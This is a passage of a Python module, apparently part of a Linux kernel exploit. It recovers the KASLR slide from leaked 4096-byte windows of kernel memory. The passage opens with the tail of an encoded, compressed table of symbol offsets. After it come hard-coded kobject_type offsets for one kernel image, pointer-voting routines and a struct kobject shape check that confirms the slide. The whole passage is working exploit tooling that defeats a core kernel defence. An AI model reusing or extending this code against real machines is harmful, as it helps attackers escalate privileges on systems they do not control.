@F_!LTrYJyZ)9|auAaTNGTdnuJ>*8G*@m6wI8B1|j)3Zvzf@M{JuLvt!hPntu-l>Qd}F8h^Uk^F)nI3(>&RD6EwnR4W=#!uwL3aF
v$a1X&VHzH?nC8|J&b_Y!}23?F2zjtv|!_3OqcTEd`bczOl7W%W){#GBlcEkWRdzngB25#Yf|&DoU7jNa-;OC*H+es)9Sc^)}<2J
#)B!cGJjFW8%}TR*>+su%-@%@fOBB=fbk0duS)*Pl*13>+Kh{wPmKpvt0PWXo3?;H0G;)8+x8Bu$aw~@N~vX4nx@e4i0Z#)MvO}@
pL!<B532F>+qTS?@t-+BpOw)3^b^m~UcngFAbhpPt&C$0hbMH>9nGxr{I47qWi@Y}0>#~!WqgKy&eP-5$_dKZ!g1&|9cfKYE08k$
8IG&;qb)fswDcC7AF@W1KeC`5M#c2padTe7bzbL{{*n;pYj{Ufi#TCEYZMG_a3z}+su`W1P$v{ibct2)8mFu4c%<&wg02DG29(d2
g!5I<cQ`gD<`$#-D~f{Lm7<*6p5o++>h9{3;^0uVQ&t8;ay!{wpf;Jm<l@foeQCZFcAus)isFQNc*VJ?z2{F4_c#A*w*S4a?qO|{
r3WpM{+%_2_J<VDU_y@6SkYT?c00R$_gh+=-Og_RyK4XAXScK4+3oE1J+l3uFlTdi`#)+k{}*g}35+!}@Tk%>OS$B2tfyXio!5+3
s~W|uGOcp{FI?VyQ<!sKTzlj1+`WLhJI?7-qukU;XAyJyjE*4XBNLD|8jtjv8&f~F=aS6bhn~CsqOyCvPWet$#$vuRZBpv<;uA@$
CG~gGtcG-WHJ%??@!jJ#Oj9)E*v#koDiiTeaca2X^sT%ux`6p5(p}6CJg)Nuf@qYd%5%O;dOaSQ>ZI6xfBN<5pFD6=8{FXCG2bBW
kdI55LL9-7v@%j3!rI+T*s0pp?LIN8T{N_L>V443@dG*HBbh4yy0PnPo?ehui{>SE{nC>8n4($6R!f<3_e?K6HibN2AA3tklXpM0
HRV{+&uNJiUxAh9!xPo8;JK*$o#OOMl=*EY<whAN`FLjeJKR5xGpt&LGDn}fuXg|Brca%G$$MU5T?OGCj7Q^%F`l(1#>IDCcJr-2
U%4fJwYcLAB243W-#+X0LOtOLudhD&JpUiX!5?get=6mBH@~~q>*aCW>0frmJL-3T%}DQVJfhQm(&7!*yi#2J8j(L|(|D8dOUBdw
hq(PWYhSAU7x6}8(BG%jg=#GRQ9N_Y{<+%Q>%S(xP`&-!V)fXwuUNR(7<}!(FN-7h{9^Tu#*wS9{&$al)UVfGSK0q(#^2VT{WtYs
|K}<%_=-3l9DDBj#p-_J4=S$_-!KNR$JqNt@q6a2H~enx$HXtSe#*G)z+HEI#%zTzdHgGlSBo!**NFEwZ*LxWgK%Fj9x;4X<?t)S
o5T^d_mk~t|26Lx_nL=p{f7DV3Yu*1JwGdseN=q4@&WO*)n{jK7q^`|ytmrRezN*S5xi3TSam}zeL_5EZ>Q7w55{?yCg)!tr3d!x
IWbr}@_VXfS*;cCiBEdglU^b2tA0v+z4rU!noV)VMEr-!B`<rsNUwVOk5{|DYTWa|>baZZUh!J-{5u2pE5>7fweox7J>sT&9`UW}
`Xkfd5DV=zebzI-Y+M^Thp&zA`hfU~xZ;hqBR?euKPOf{DBcg5c|3miL*fZf{$`NBsXnQ+!mxkoWta8dYOD;;d7bk%aqUvv`C&ni
XI%WOkBYw*|5^OK`2HUipBGc(PsOLiyAQrFet+dJ#p^21Kl+H)Co4~R%yYl*ZM9>>)^p&%!k3NzRQ;xSv+=3wYs6q?+;6<neCa>c
u6wO`L;J&(D}$gorhcRL2S)G-;l4|3HDW7{FS_u^O-J_rz~$Fn_j<8*<No)GcNqUsyy#x>TjJfu(T|9qH#+It#eucoGQQZ{7yhbo
_=;o4j$L)EWu3Tf&;E&V(-YOL%ReJNRQZ~C%z?YVC7$v(=(OuE%;JTG&x^;6Ye%m77x5+ImP4(BpE15(iQ^v^!#s~Ebh`4QYtM^+
;KpP3ys3Gw_-*k<@haop;!lnD7|Z88`Ul@yd1L#rSG`NTS!Dau__mWmz5F*T7yU}@HO9?<AYYip@~JOwT&k@9Dt^v*ZzF!6_#5#J
b5i|j<IXtFjxGO|c$fGq<AS#f&-<Y9?&^|y%JY{VkuCp(cx&Z3Cyj53pAbK6e68}cBL0#Q$6qyW`mFK%zo;#~w(<(`=nqx~hcnB4
uNeHbamgD+XDz(OQtF?LeA9Tn_yuva_4Lu9N4~!HSK>n=J*JiqU-Odph|h{w8(00I;XU`a#07s`z5PXRuOGSfp4Oj1!!8_p?3XKh
f28t;>K}@WT8;avUp1b1`_+xs&94);jXotlh_3x={U5{&e_7n{1>-5t4_^KY74L72FN$~8;&&Jyt^N{(>yI1vn?EAnDz5*e`2X8`
*61jzG|zYI(bbje?y7XBbMvkwy-nxY9Y`RO0L>eOFfm35Aku&X5g0)o5gZ%}pN$ZV;0iJ@G!HedGY;#_0_u!L#SuM&2R-;0*Kyi|
%ev#7HAi&GIJ)lrZdE6(d-fdn?4JFzxt(;<x4LfK`@Qb{?)SK5r^p|L-+-ET6rLp!^(grR%;|@4xIEJIG~8N2?}X62hLZW!;qnO&
!MwH|<Z*!(?1oS@`nmM1{4<z*20jrQ4nXZrA$BJ;FKhmHvUaz7^W_$(Q&+4Q>#r+lubMK(=o5YSka4BmasTp(k(G053JNOeirS;l
lvnj8#Eg=12JepAvWht?4wJh`FS#I}gX_=2<&P47Lj&Ddbkn*=pfR?kEc~4C5d79xw;L9G|6TGbc?Qb&z{kYzZ#@X5^|bMXP^Ct$
nK^?RW6wjq{}iZeO3NeKR&s6SrddVN%J6G0k6|Re6CQ+h^d&(px&-H49d&O*njx^PxnbJP_rY6mk#SRe>JK-Td_tBM6l^LD1yl>#
7fy@Of=N4JT+Ey@rKM#TZ0P|l33-o``F{&^=4J7=*11cXTB~pPKv;QEJm!)n)M`6mY9DB|%etmK4x>-8)xZF}3=0l}zO)CD@F>jk
w^ZLQOh`;xGg{Lw*R&F?<cjG=+tO`t7n~CQ3bXp)0z4#dF_NTa5DvoF#$}<^@4(_?Vq4uWp{~;JS$$F50ef7r^WL|l2VBAMK6nz^
)%V~qFd5StSyFaY<4$4WjNshsuKNiT-UpLt?b_~_V04eT9bOQB^k)+L2jTDG6?hxIR@6N8WAOha_a)Jo_eb$=q4p8-D=-3^H|=CX
;!T)ikx<~ugTh*^G6j1WD?dygWw3hMeG!h3RsG`Vee$dDJK?Y}2%!m~HgymA9r+aerI&;YBys@0Z`93Pz2GsDRB3R+?Sfjc`70=D
ZB;j`V?vWxgyz-P-FOb_Zn+}76@qnjFN@LY#+DthWC#2PcEQ^9TlSOl@DnIL4aKW#)|t07wB61o%qPfeuw?XY%}JQrxqMoAL-}1$
yB`V*3!BXCBx1pqhHJNkt17Fi!r{trIBXbGqT#vcpyEmCG3j_tc+tE?v8JY`Ct=e~ZwY6h`Kqq2CyBA)5V?8P<n}8LK-E@Qx^P;E
wmiyYrnfs(v!ISLsrVdhXN$H4^N&hBaN{oMSk(P*q^*x^g_iN-Yis94$6sJV;5ghRT)R94#uKhZV;&GAiF=^4F|;98W>gr)4Vb=+
pAj^R{r(J$*P-b8`uhB5;m0!$iv=fKdq`cYVJvExQ1b>c9}(NHnr^`vVd}47{o>2ky$hDtopQMk$$7hE_r&RSCB;)FuKH8%G1#q~
lh*u;>o%>uq@%)IMd?gB`>0}sJ3B16v9fJLsKzkXuY8zji>ph<-_3~Ye)%3U*6%Nyeo$Om^lLaTcP$$r6_rW2mo(QcxB!tzd}1F2
SI_+fD#|K?JDK=+3bw+;Eq<QLot5W>(2Mf>FsJQ#Hsk&UE|9jXlQ8NW%-##T$wk6=y$5{Ssu}p*2LFnK@O#lH3%)PDB6L4U+BbYf
0v|Hwt2Uki<8H`H3r6Wp0n^_LEAJ3mOAnA;Bqbg81cJ>*N-ivjoP%9L!6#C|+hRWx#VxEDJ#hV)lj0Yy`yjZFyh#3${8aS&qnF5^
VAd|NyrufqQ__u-eDkAKCrIH@MzHrn^M2y5{8Xq|^-H!OnDiVxC8i0@Pm%DdeXcQwgqj_~E2Qvc;xB)d7{+_#6_~y5DVTjPxdc5D
y+~G<o)yoKLw_@&>lFN4ywbQKN`t#dM^laOpW!2MV)^9<-~+gN;nmgZ{PxJW+J@R_>6)`7()c-y+d(3yVL{ErS4rXbmRd0Sx9%i~
lmx?_jX!Le_E-3Uv1~g@<%B}U8OTeKA169mK7$uw`7Im!$UnhX%Dckt(w~`RxYzX|jGOQ8`VeMRKSC<LaNqid5R5$|c76)+J@B>o
nrx(?#DXgarQ_loLg-F-PrN4hoI1a{hZLlla9RE}+#wy355mWy&o{B`2pEygkrSkILCu$NOxy;q3sEB!t~(BkX|R?_C5`SO#+_v0
RzYjMda{ug%2Mzw1opwGzmpal+SfowO=0w0H`h1`+Jj^d1ZNtJFT=(=q^Vox8KXya`~ljHKGL;*e0Qy3)bxTe{~=e2@quV;Vp8-M
;(l0Sw6!q`=~!y~l&tOkQ4f3$s|_RHFn$mWK22VLJ0RGx6~=|CZ#&Kq{{oz6@2e9p!0WJXL)DBoVa-{g^KN(oo*^waFc^}L;4!w~
S=o9&X`kfxSKiM))~`AO(XsXQ(dgLkEsjP{K(F|Oc!X3&%fm%XGR%0`^%7LSuN@&Y)y&qwmM#{@6BgPbEw&8T?Ui#po~>JaLwz#Q
ZR#7=<%E@|43=4D>NA10V>!Aijae2brwdLUWs^X_(s6B0E%ueuVD$=CN@ibYKfRv`I?suL`C8aYpS$N;eCb}nA8o}jVHDE^Wk*Q}
Si+Dd%x+^kDO=7D>v(#`7mwBYET+Ed%CMIK6~Ui&{b#R(Si;inSH?Xpk#au%w+rtP`R;dOiU+0v@_ad%a!hB6A%?G|C#NTWR~ObH
Md-hN%8+6j04VL$P^Au_9*z+=7V3zO*6c#94nbnMIIz(Jiz{kMCc^W(lwQPUF?#v-zM(4tMb2@{vNuO#e+0qnQr%ujW<w-tvR>zV
3*YgDUXEvp;mddHi9zrbB`{oCh{eo^*XI&tk2hD6bIo2|*8=_SL0Qgmxl|Wb@+#YzvcJC2?a7n#b={jHF~2J}*N3O_<tIFTGoEnM
0@0I~();sF>$>!eVft3R5zQ}owOmCjP79ixs|9>6udcXQ7d&cSAf=~P9+Ol>Wi_&t6E-&*K1q{Z>{*Id6ksY+j^y^^$p?zh?eV(<
Il88Mauj!t;&r>dE|1D6TlVPQJeT3g$@OY9n1`q9sd(f`K*96I&Zq(+H!btyB~*>oxdR#=)}!k=p1h#P7r;b+Iva=LRV5YkDXMPS
t$M7u`3~fXzGISxr%1R0MWv(qA*CnBs5C(Hy}4>tdKP9IORI+8>-8D^(n*isgIR?Q!<`%33z1>ZkG((*JVnW!lM|pN{hrizA>G6j
@3i0%<*L2l@`#$^^5q85+sP_QDXFPxRT(KGWu%Ohkup+7%1HS?FCP)*B>e9+*N1E2tP-<}LPyH~xQwJ!{(oGo%r3*1kGsU9{|e&Z
7i!-%dkdXZ+`1%5dE<&De#rdB617ayByYY}rD=x2>q<1O82?I<dX08c^)ftljfTRsi_+PqRuE;EYP5>!_0M}yM>n%ynMXTGR=F}B
)6tq3p=fyKm$(g8!Gv6Z;jI)c!%QusifymXSj^2{lixYiqS?!>v1|yaQTGAnk~}8r7Q}5sc=iSh4?n|Q5dOfdJs3@A%9VoIuVY-*
@5YR|v`gV3VeEORxMT8K#k68jmNp%`v7P*L0HX_WkHs9eC-W+eW^eM~J`6rR0|?!&%Ctjye{l@0qHR#77-(s6+wiO`>$DC4lHG_N
;&x(+V`n0g>4gaE%+`_Bi*ayR5o2!=o@CP^+~kf1c}(k*vV^21D0;?vpXHjMJJw!3W;p{e(EyHj66~7oRbcXq8XCq;%ju)jzf7YX
)OMn5b{88^zlgB0o$>XUF4mf6f}>ead55}y12Pi`bJK1`(H)TU_)}hkHhpd|$E#+%c?i>pE*f#}h+A<>NxSSzwB53Xk)m7NAwo0z
lcI^pMGEOlio;$3*qAWv1p$JBTTo_7wje`VJZ~`XB>Sd4YK(d;j_Z80iF;iPITF~O7QAI-J5!<kpioZU3BJ3>iP3flU>De*%Us!X
nsK8bgvgl=k|2)<#^?|G-Tp4(3Gywwi})6ZnVg**FygKr1Fw!x5gTz=kO>Lyk>E11qnx8?JU)cS3=84?;Od=%ZSDsvYxd`K%L#{f
EbU8`Ww8VY6oU&-wP10w)xnqP(YIYbiZSe#0Y*dKFq2?+fC+~ozDjKqZ1AT9CEJ_B+-N`0blgoM5vtIE3>c}i4~v}Z+>s$Vu~_G_
L9t9nC|R7)IQL`jNfX^iIQRgFZdVRmVo$gFaoxg3)$cR~zAUJq<B6UT8Jx+f<sjOLIabpWMiKHR%|ZKKD~q6&Z0{8I{{X>UzuN@X
5rN{6G9$*cwv6PV%;Cn<+XTwJR-DHQjN6^9T#UhsWjncWN$sFQ8IrmBpseuBmX2J&J9XP3MftWD%{Pk;3Yv;x>T#qf)`=JspbjU*
kd%rsJ1=gGc5y(BX7W)(@gUNe!+FC#NV*Mor)|g|AlZ*)U_ii8^i^S_jCbP*PZG=*pXs5ViH|0X)B)p~D5j%u(C;`k+5e-<KO%;R
SvbItOad?%a5tZ!s~J2os56=p11M_a@nnl5iI6VDYsDcR!8+S5$__0cqAWWzjG|;=APch2N51thY5_J$v}f*jzQ_cr{gKlXab$5O
TRgSpGC{od+S~m&MKBpj#lQnZbVi)%&$nW|7~U}En&C`GszB_Rij$C4H?w=ohefjnlCWna(-D_uB-_0xLqYn0G)yy0?sYTP7ywbj
N!X0oo>bJ4*p3*c3HI=Q!sj!rdB@K^-b8)9u6)CPj7`gyWID1=oJBDs*VDjM7MwY_3!bJo55wBD(^Bhay^4|z0tHia&}<YrQ=gcT
BUwIuOzM&$gHC2(4}jeq&l+Z1Bv52nSvMo%Y#QVfnqt#OPC}t(R<dl0$oO^{nt4I9Q43|=D0AXzNBVQg%#%)wS=^~}-A%V~beiL+
82M0)QQn`7U^O>7tClYdEk{f+Qb+<{u^HK`2Q~yWfAC;>wwObdnY|7y6pH?BSjDK$OhUFqL#{AW3Le10=QyM}CN=TgkPJul+nmsA
FUU*_Q=3`NVlJllW)^gM%443DGk8iQK@6b$V~T35KbHr5TPCL@%oJ}iMh#$;w{9<-pe)Jgmtvv-yUMgpcI*ns*@6zM9Fq=4;UcFw
v=Zp&$WQOpob_*Ni^Yf#e+0|A*<$O5{{XErDs=
"""

# the 40 kobj_type instances of this image: offsets usable without any
# external System.map (shape check + readable debug output)
KTYPE_SYMS = (
    (0x1140780, 'netdev_queue_ktype'),
    (0x1140980, 'rx_queue_ktype'),
    (0x16521e0, 'module_ktype'),
    (0x1658ec0, 'sugov_tunables_ktype'),
    (0x16c9ec0, 'irq_kobj_type'),
    (0x170cd20, 'klp_ktype_func'),
    (0x170cd60, 'klp_ktype_object'),
    (0x170cda0, 'klp_ktype_patch'),
    (0x1754880, 'slab_ktype'),
    (0x175df20, 'ktype_cdev_dynamic'),
    (0x175df60, 'ktype_cdev_default'),
    (0x17943e0, 'ext4_feat_ktype'),
    (0x1794420, 'ext4_sb_ktype'),
    (0x17b4f40, 'elv_ktype'),
    (0x17b73e0, 'blk_queue_ktype'),
    (0x17b7b00, 'blk_mq_hw_ktype'),
    (0x17b7b40, 'blk_mq_ctx_ktype'),
    (0x17b7b80, 'blk_mq_ktype'),
    (0x17ba860, 'integrity_ktype'),
    (0x17bdc60, 'kset_ktype'),
    (0x17bdca0, 'dynamic_kobj_ktype'),
    (0x17bf480, 'pci_slot_ktype'),
    (0x17c0560, 'acpi_data_node_ktype'),
    (0x17c9480, 'acpi_hotplug_profile_ktype'),
    (0x17ccd80, 'cppc_ktype'),
    (0x17cff60, 'hyp_sysfs_kobj_type'),
    (0x17d7ea0, 'iommu_group_ktype'),
    (0x17d8cc0, 'class_dir_ktype'),
    (0x17d8d80, 'device_ktype'),
    (0x17e55e0, 'bus_ktype'),
    (0x17e5620, 'driver_ktype'),
    (0x17e57c0, 'class_ktype'),
    (0x18073e0, 'ktype_cpufreq'),
    (0x1814240, 'ktype_state_cpuidle'),
    (0x18144e0, 'ktype_cpuidle'),
    (0x1814bc0, 'dmi_sysfs_entry_ktype'),
    (0x1814d40, 'dmi_system_event_log_ktype'),
    (0x1816020, 'esre1_ktype'),
    (0x18465a0, 'memmap_ktype'),
    (0x18465e0, 'map_ktype'),
)
KTYPE_OFFS = frozenset(o for o, _ in KTYPE_SYMS)
KTYPE_NAMES = dict(KTYPE_SYMS)

# a handful of frequent, useful names for readable debug output
NICE_NAMES = dict(KTYPE_SYMS)
NICE_NAMES.update({
    0x164a7e0: 'init_user_ns',
    0x1fac100: 'tomoyo_kernel_domain',
    0x13e490: 'css_release',
    0x4af450: 'hd_struct_free',
    0xe457c0: 'ext4_file_operations',
    0x18334e0: 'tcp_prot',
    0xed9da0: 'ipv4_specific',
    0xe39380: 'anon_pipe_buf_ops',
    0x6b6190: 'sock_def_readable',
    0x6b5bc0: 'sock_def_write_space',
    0xedeca0: 'unix_stream_ops',
    0xe3a140: 'simple_dentry_operations',
})

_CACHE = {}


# --------------------------------------------------------------------------
# symbol table
# --------------------------------------------------------------------------
def _leb128_decode(raw):
    out = []
    val = 0
    shift = 0
    for b in raw:
        val |= (b & 0x7f) << shift
        if b & 0x80:
            shift += 7
        else:
            out.append(val)
            val = 0
            shift = 0
    return out


def _leb128_encode(values):
    out = bytearray()
    for v in values:
        while True:
            b = v & 0x7f
            v >>= 7
            if v:
                out.append(b | 0x80)
            else:
                out.append(b)
                break
    return bytes(out)


def _symtab_zbytes(b85=None):
    """The zlib stream as embedded (or as generated by build_symtab)."""
    b85 = SYMTAB_B85 if b85 is None else b85
    return base64.b85decode("".join(b85.split()))


def _symtab_payload(b85=None):
    """The decompressed LEB128 delta payload."""
    return zlib.decompress(_symtab_zbytes(b85))


def symtab():
    """Sorted tuple of symbol offsets (relative to KTEXT)."""
    if "offs" not in _CACHE:
        raw = _symtab_payload()
        offs = []
        acc = 0
        for d in _leb128_decode(raw):
            acc += d
            offs.append(acc)
        _CACHE["offs"] = tuple(offs)
        _CACHE["set"] = frozenset(offs)
        buckets = {}
        for o in offs:
            buckets.setdefault(o % KSTEP, []).append(o)
        _CACHE["buckets"] = buckets
    return _CACHE["offs"]


def symset():
    symtab()
    return _CACHE["set"]


def _buckets():
    symtab()
    return _CACHE["buckets"]


def build_symtab(system_map):
    """Rebuild the packed table from a System.map.  Returns (payload, b85)."""
    offs = set()
    with open(system_map) as fh:
        for line in fh:
            parts = line.split()
            if len(parts) < 3:
                continue
            try:
                addr = int(parts[0], 16)
            except ValueError:
                continue
            if addr < KTEXT:
                continue
            off = addr - KTEXT
            if off >= SLIDE_MAX:
                continue
            offs.add(off)
    offs = sorted(offs)
    payload = zlib.compress(
        _leb128_encode([offs[0]] + [b - a for a, b in zip(offs, offs[1:])]), 9)
    b85 = base64.b85encode(payload).decode()
    return payload, b85, len(offs)


# --------------------------------------------------------------------------
# blob scanning
# --------------------------------------------------------------------------
def _u64(blob, off):
    return struct.unpack_from("<Q", blob, off)[0]


def _iter_words(blob, residue, win):
    lo, hi = win
    for o in range(residue, len(blob) - 7, 8):
        q = _u64(blob, o)
        if lo <= q < hi:
            yield o, q


def residue_counts(blob, win=(WIN_LO, WIN_HI)):
    """How many kernel-text-range words sit at each of the 8 alignments."""
    return [sum(1 for _ in _iter_words(blob, r, win)) for r in range(8)]


def detect_residue(blob, win=(WIN_LO, WIN_HI)):
    """(residue, counts).  residue is None when the blob holds no such word."""
    counts = residue_counts(blob, win)
    if not any(counts):
        return None, counts
    return counts.index(max(counts)), counts


def scoreboard(blob, residue, win=(WIN_LO, WIN_HI), step=KSTEP,
               slide_max=SLIDE_MAX):
    """Counter{slide: number of words landing exactly on a symbol start}."""
    lo, hi = win
    buckets = _buckets()
    votes = collections.Counter()
    for _o, q in _iter_words(blob, residue, win):
        t = q - KTEXT
        if t < 0:
            continue
        bucket = buckets.get(t % step)
        if not bucket:
            continue
        i = bisect.bisect_right(bucket, t)          # off <= t     (s >= 0)
        j = bisect.bisect_right(bucket, t - slide_max)  # off > t-SLIDE_MAX (s < SLIDE_MAX)
        for k in range(j, i):
            votes[t - bucket[k]] += 1
    return votes


def _near_miss(blob, residue, win, slide, radius=0x40):
    """Diagnostics: how many in-window words are within +-radius of a symbol."""
    want = []
    offs = symtab()
    for _o, q in _iter_words(blob, residue, win):
        t = q - KTEXT - slide
        i = bisect.bisect_left(offs, t)
        best = None
        for k in (i - 1, i):
            if 0 <= k < len(offs):
                d = offs[k] - t
                if best is None or abs(d) < abs(best):
                    best = d
        if best is not None and abs(best) <= radius:
            want.append(best)
    return want


def hits_detail(blob, residue, slide, win=(WIN_LO, WIN_HI), names=None):
    """[(blob offset, symbol offset, name)] for one slide hypothesis."""
    names = names or NICE_NAMES
    S = symset()
    out = []
    for o, q in _iter_words(blob, residue, win):
        t = q - KTEXT - slide
        if t in S:
            out.append((o, t, names.get(t, "+0x%x" % t)))
    return out


# --------------------------------------------------------------------------
# optional kobject shape confirmation
# --------------------------------------------------------------------------
def kobject_chunks(blob, slide, rodata=(RODATA_LO, RODATA_HI), reader=None,
                   ktype_offs=None, ktype_names=None):
    """Well-formed 64-byte struct kobject chunks for one slide hypothesis.

    A chunk counts when, at the same base offset:
      name  (+0x00) -> offset inside .rodata (and printable, if `reader`)
      ktype (+0x28) -> offset of a real *ktype data symbol
      kref  (+0x38) -> 1 .. 0x100000
    The scan is byte-wise (independent of the word residue) and cheap.
    """
    ktype_offs = KTYPE_OFFS if ktype_offs is None else ktype_offs
    ktype_names = KTYPE_NAMES if ktype_names is None else ktype_names
    out = []
    end = len(blob) - KOBJ_STRIDE
    for base in range(0, end + 1):
        kt = _u64(blob, base + KOBJ_KTYPE)
        koff = kt - KTEXT - slide
        if koff not in ktype_offs:
            continue
        nm = _u64(blob, base + KOBJ_NAME)
        noff = nm - KTEXT - slide
        if not (rodata[0] <= noff < rodata[1]):
            continue
        kref = struct.unpack_from("<I", blob, base + KOBJ_KREF)[0]
        if not 1 <= kref <= 0x100000:
            continue
        rec = dict(off=base, name_off=noff, ktype_off=koff,
                   ktype=ktype_names.get(koff, "?ktype"), kref=kref)
        if reader is not None:
            # `noff` is already a *static* image offset (slide removed), so
            # the vmlinux on disk is read at KTEXT + noff.
            s = reader(KTEXT + noff, 24)
            if s is None:
                continue
            text = s.split(b"\x00", 1)[0]
            if not text or any(c < 0x20 or c > 0x7e for c in text):
                continue
            rec["name"] = text.decode("ascii", "replace")
        out.append(rec)
    return out


# --------------------------------------------------------------------------
# the vote
# --------------------------------------------------------------------------
def _vote_once(blob, win, min_hits=MIN_HITS, ratio=MIN_RATIO, confirm="auto",
               residue=None, step=KSTEP, names=None, reader=None):
    """One scoring pass over one explicit window."""
    info = dict(blob_len=len(blob), win=win, step=step, residue=None,
                residue_counts=None, n_words=0, best=None, best_hits=0,
                second=0, second_slide=None, top=(), ratio_ok=False,
                hits_ok=False, accepted=False, confirmed=None, chunks=(),
                hits=(), distinct=(), reason="", scan=[])
    if residue is None:
        residue, counts = detect_residue(blob, win)
        info["residue_counts"] = counts
    if residue is None:
        info["reason"] = "no kernel-text-range word in the blob"
        return None, info
    info["residue"] = residue
    info["n_words"] = sum(1 for _ in _iter_words(blob, residue, win))

    votes = scoreboard(blob, residue, win, step)
    if not votes:
        info["reason"] = "every candidate slide scored 0"
        return None, info

    top = votes.most_common(5)
    best, best_hits = top[0]
    second = top[1][1] if len(top) > 1 else 0
    info.update(best=best, best_hits=best_hits, second=second,
                second_slide=top[1][0] if len(top) > 1 else None, top=top)
    info["hits_ok"] = best_hits >= min_hits
    info["ratio_ok"] = best_hits >= ratio * max(second, 1) if second else True
    if not (info["hits_ok"] and info["ratio_ok"]):
        info["reason"] = ("too few hits (%d < %d)" % (best_hits, min_hits)
                          if not info["hits_ok"] else
                          "ambiguous (%d < %d x %d)" % (best_hits, ratio, second))
        return None, info

    info["hits"] = hits_detail(blob, residue, best, win, names)
    seen = collections.Counter(n for _, _, n in info["hits"])
    info["distinct"] = tuple(sorted(seen.items(), key=lambda kv: -kv[1]))

    if confirm in ("auto", "require"):
        info["chunks"] = kobject_chunks(blob, best, reader=reader)
        info["confirmed"] = len(info["chunks"]) >= 2
        if confirm == "require" and not info["confirmed"]:
            info["reason"] = ("shape check failed (%d well-formed kobject chunk)"
                              % len(info["chunks"]))
            return None, info
    info["accepted"] = True
    info["reason"] = "accepted"
    return best, info


def vote_slide2_ex(blob, min_hits=MIN_HITS, ratio=MIN_RATIO, confirm="auto",
                   residue=None, win=None, step=KSTEP, names=None,
                   reader=None, debug=False):
    """Return (slide|None, info).  info carries the whole scoreboard.

    ``win=None`` (default) runs the two-pass scan:
      pass 1  [0xffffffff80000000, 0xffffffffc0000000)  -- no module pointer can
              appear here, so the scoreboard noise is minimal (this is the
              window of the brief; it covers all slides <= 0x3d800000, 96.3%)
      pass 2  [0xffffffff80000000, 0xffffffffc3800000)  -- only if pass 1 fails;
              needed for the top 19 slides, where the image runs past
              0xffffffffc0000000 and lives in the same numeric range as the
              module area (measured cost: the good blob's runner-up climbs
              from 1 to 4, i.e. the margin drops from 20x to 5x)
    """
    passes = ((WIN_LO, WIN_HI_BRIEF), (WIN_LO, WIN_HI)) if win is None else (win,)
    history = []
    for k, w in enumerate(passes):
        slide, info = _vote_once(blob, w, min_hits=min_hits, ratio=ratio,
                                 confirm=confirm, residue=residue, step=step,
                                 names=names, reader=reader)
        info["pass"] = k + 1
        history.append(dict(pass_=k + 1, win=w, best=info.get("best"),
                            best_hits=info.get("best_hits", 0),
                            second=info.get("second", 0),
                            n_words=info.get("n_words", 0),
                            reason=info.get("reason", "")))
        info["scan"] = list(history)
        if slide is not None:
            break
        if info.get("n_words", 0) == 0 and k + 1 == len(passes):
            break
    if debug:
        for h in history:
            print("  pass %d window=[0x%x,0x%x) words=%d best=%s hits=%d "
                  "second=%d -> %s" % (h["pass_"], h["win"][0], h["win"][1],
                                       h["n_words"],
                                       "0x%08x" % h["best"] if h["best"] is not None else "-",
                                       h["best_hits"], h["second"], h["reason"]))
        print(format_scoreboard(info))
    return slide, info


def vote_slide2(blob, **kw):
    """Return the KASLR slide of one leaked 4096-byte window, or None."""
    slide, _info = vote_slide2_ex(blob, **kw)
    return slide


def _union_once(blobs, win, min_hits=MIN_HITS, ratio=MIN_RATIO, confirm="auto",
                step=KSTEP, names=None, reader=None):
    total = collections.Counter()
    per = []
    for b in blobs:
        r, _c = detect_residue(b, win)
        if r is None:
            per.append((None, 0, 0))
            continue
        sb = scoreboard(b, r, win, step)
        total.update(sb)
        per.append((r, sum(1 for _ in _iter_words(b, r, win)), sum(sb.values())))
    info = dict(blob_len=sum(len(b) for b in blobs), win=win, residue=None,
                residue_counts=None, n_words=sum(p[1] for p in per),

                window_residues=per, best=None, best_hits=0, second=0,
                second_slide=None, top=(), ratio_ok=False, hits_ok=False,
                accepted=False, confirmed=None, chunks=(), hits=(),
                distinct=(), reason="", windows=len(blobs), scan=[])
    if not total:
        info["reason"] = "no kernel-text-range word in any window"
        return None, info
    top = total.most_common(5)
    best, best_hits = top[0]
    second = top[1][1] if len(top) > 1 else 0
    info.update(best=best, best_hits=best_hits, second=second,
                second_slide=top[1][0] if len(top) > 1 else None, top=top)
    info["hits_ok"] = best_hits >= min_hits
    info["ratio_ok"] = best_hits >= ratio * max(second, 1) if second else True
    if not (info["hits_ok"] and info["ratio_ok"]):
        info["reason"] = "union vote below threshold"
        return None, info
    out = []
    for b in blobs:
        r, _c = detect_residue(b, win)
        if r is not None:
            out.extend(hits_detail(b, r, best, win, names))
    info["hits"] = out
    seen = collections.Counter(n for _, _, n in out)
    info["distinct"] = tuple(sorted(seen.items(), key=lambda kv: -kv[1]))
    if confirm in ("auto", "require"):
        info["chunks"] = kobject_chunks(blobs[0], best, reader=reader)
        info["confirmed"] = len(info["chunks"]) >= 2
        if confirm == "require" and not info["confirmed"]:
            info["reason"] = "shape check failed"
            return None, info
    info["accepted"] = True
    info["reason"] = "accepted"
    return best, info


def vote_union(blobs, min_hits=MIN_HITS, ratio=MIN_RATIO, confirm="auto",
               win=None, step=KSTEP, names=None, reader=None, debug=False):
    """Vote over the union of several leaked windows (each keeps its residue).

    Several 4096-byte windows from different slots/reads are scored
    independently and their scoreboards summed; the same thresholds apply.
    ``win=None`` means the same two-pass scan as vote_slide2_ex().
    """
    passes = ((WIN_LO, WIN_HI_BRIEF), (WIN_LO, WIN_HI)) if win is None else (win,)
    history = []
    for k, w in enumerate(passes):
        slide, info = _union_once(blobs, w, min_hits=min_hits, ratio=ratio,
                                  confirm=confirm, step=step, names=names,
                                  reader=reader)
        info["pass"] = k + 1
        history.append(dict(pass_=k + 1, win=w, best=info.get("best"),
                            best_hits=info.get("best_hits", 0),
                            second=info.get("second", 0),
                            n_words=info.get("n_words", 0),
                            reason=info.get("reason", "")))
        info["scan"] = list(history)
        if slide is not None:
            break
    if debug:
        for h in history:
            print("  union pass %d best=%s hits=%d second=%d -> %s" % (
                h["pass_"],
                "0x%08x" % h["best"] if h["best"] is not None else "-",
                h["best_hits"], h["second"], h["reason"]))
        print(format_scoreboard(info))
    return slide, info


def format_scoreboard(info):
    lines = []
    lines.append("  blob=%d B  window=[0x%x,0x%x)" % (
        info.get("blob_len", 0), *(info.get("win") or (WIN_LO, WIN_HI))))
    if info.get("residue_counts"):
        lines.append("  residue counts (off==r mod 8): %s -> r=%s" % (
            info["residue_counts"], info.get("residue")))
    lines.append("  in-window words: %d  candidates: %d" % (
        info.get("n_words", 0), len(info.get("top") or ())))
    for slide, hits in (info.get("top") or ()):
        mark = " <= best" if slide == info.get("best") else ""
